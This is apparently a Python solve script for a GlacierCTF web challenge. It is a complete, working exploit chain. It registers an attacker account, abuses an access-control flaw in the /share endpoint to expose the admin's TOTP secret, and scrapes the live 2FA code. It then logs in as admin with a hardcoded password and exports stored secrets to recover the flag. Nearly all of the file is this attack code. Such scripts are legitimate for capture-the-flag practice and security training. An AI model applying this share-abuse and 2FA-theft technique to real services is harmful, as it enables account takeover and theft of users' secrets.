#!/usr/bin/env python3
import base64
import json
import os
import re
import socket
import sys
import time
from typing import Optional
from urllib.parse import urljoin

import requests


ADMIN_EMAIL = "admin@istra.tor"
# Final admin password after bootstrap script changes it
ADMIN_PASSWORD = "VGzfzvSRYsz_yEgcwP4-FYVbLWrSEFMB"
# ID of the admin's "Flag OTP" secret
FLAG_SECRET_ID = 1883621791600913937


def wait_for_server(base: str, timeout: int = 60) -> None:
    """Wait until the remote app responds with 200/302 on /."""
    deadline = time.time() + timeout
    url = urljoin(base, "/")
    while time.time() < deadline:
        try:
            r = requests.get(url, timeout=5, allow_redirects=False)
            if r.status_code in (200, 302):
                return
        except requests.RequestException:
            pass
        time.sleep(2)
    raise SystemExit("Server did not become ready in time")


def get_instance_url() -> str:
    """
    Either take the base URL from argv[1], or fetch it by talking to
    the nc frontend at challs.glacierctf.com:13384.
    """
    if len(sys.argv) > 1:
        return sys.argv[1].strip()

    host = "challs.glacierctf.com"
    port = 13384
    with socket.create_connection((host, port), timeout=10) as sock:
        # Start a new instance by sending ENTER, then read until we see the URL
        sock.settimeout(5)
        sock.sendall(b"\n")
        chunks = []
        while True:
            try:
                chunk = sock.recv(4096)
            except OSError:
                break
            if not chunk:
                break
            chunks.append(chunk.decode(errors="ignore"))
            if re.search(r"https?://[^\s]+", "".join(chunks)):
                break
        data = "".join(chunks)

    m = re.search(r"https?://[^\s]+", data)
    if not m:
        raise SystemExit(f"Could not find instance URL in nc output: {data!r}")

    url = m.group(0)
    # Strip possible ANSI color sequences trailing after the URL
    url = url.split("\x1b", 1)[0]
    return url.strip()


def register_and_login_attacker(session: requests.Session, base: str) -> None:
    email = f"attacker+{os.urandom(4).hex()}@example.com"
    password = "password123"

    r = session.post(
        urljoin(base, "/register"),
        data={"email": email, "password": password},
        timeout=10,
    )
    # If email already exists, that's fine; we'll just log in.

    r = session.post(
        urljoin(base, "/login"),
        data={"email": email, "password": password},
        timeout=10,
        allow_redirects=False,
    )
    if r.status_code not in (200, 302):
        raise SystemExit(f"Attacker login failed: {r.status_code}")


def create_admin_share(session: requests.Session, base: str) -> str:
    """
    Abuse the /share bug to create a share link for the admin's flag secret.
    Returns the full share URL.
    """
    r = session.post(
        urljoin(base, "/share"),
        headers={"X-Requested-With": "XMLHttpRequest"},
        data={"secret_id": str(FLAG_SECRET_ID), "hours": "24"},
        timeout=10,
    )
    if r.status_code != 200:
        raise SystemExit(f"/share returned {r.status_code}: {r.text}")

    try:
        data = r.json()
    except json.JSONDecodeError:
        raise SystemExit(f"Failed to decode /share JSON: {r.text!r}")

    if not data.get("success"):
        raise SystemExit(f"/share failed: {data}")

    share_url = data.get("share_url")
    if not share_url:
        raise SystemExit(f"No share_url in /share response: {data}")

    return share_url


def extract_totp_from_share(share_html: str) -> str:
    """
    Extract the 6-digit TOTP code from the view_shared.html page.
    The code is rendered inside the big <h1> element.
    """
    m = re.search(r"<h1[^>]*>\s*(\d{6})\s*</h1>", share_html)
    if not m:
        raise SystemExit("Failed to extract TOTP code from share page")
    return m.group(1)


def get_admin_totp(session: requests.Session, share_url: str) -> str:
    r = session.get(share_url, timeout=10)
    if r.status_code != 200:
        raise SystemExit(f"GET {share_url} failed: {r.status_code}")
    return extract_totp_from_share(r.text)


def login_as_admin(session: requests.Session, base: str, otp_code: str) -> None:
    r = session.post(
        urljoin(base, "/login"),
        data={
            "email": ADMIN_EMAIL,
            "password": ADMIN_PASSWORD,
            "otp_code": otp_code,
        },
        timeout=10,
        allow_redirects=False,
    )
    if r.status_code not in (200, 302):
        raise SystemExit(f"Admin login failed: {r.status_code} {r.text[:200]!r}")


def export_and_get_flag(session: requests.Session, base: str) -> str:
    r = session.get(urljoin(base, "/export"), timeout=10)
    if r.status_code != 200:
        raise SystemExit(f"/export failed: {r.status_code} {r.text[:200]!r}")

    try:
        data = r.json()
    except json.JSONDecodeError:
        raise SystemExit(f"Failed to decode /export JSON: {r.text!r}")

    secrets = data.get("secrets") or []
    flag_b32: Optional[str] = None
    for s in secrets:
        if s.get("name") == "Flag OTP":
            flag_b32 = s.get("secret_key")
            break

    if not flag_b32:
        raise SystemExit("Could not find 'Flag OTP' in exported secrets")

    flag = base64.b32decode(flag_b32).decode("ascii", errors="ignore")
    return flag


def main() -> None:
    base = get_instance_url()
    # Normalise: drop trailing newline/spaces
    base = base.strip()

    print(f"[+] Target base URL: {base}")

    print("[+] Waiting for challenge instance to boot...")
    wait_for_server(base)

    s = requests.Session()

    # 1) Become a normal user (attacker)
    register_and_login_attacker(s, base)
    print("[+] Logged in as attacker")

    # 2) Abuse /share to create a link for the admin's flag secret
    share_url = create_admin_share(s, base)
    print(f"[+] Created share URL for admin flag secret: {share_url}")

    # 3) Visit the share URL and steal the current TOTP
    otp_code = get_admin_totp(s, share_url)
    print(f"[+] Stole admin TOTP code: {otp_code}")

    # 4) Log in as admin with 2FA
    login_as_admin(s, base, otp_code)
    print("[+] Logged in as admin")

    # 5) Export secrets and recover the flag
    flag = export_and_get_flag(s, base)
    print(f"[+] Flag: {flag}")

if __name__ == "__main__":
    main()
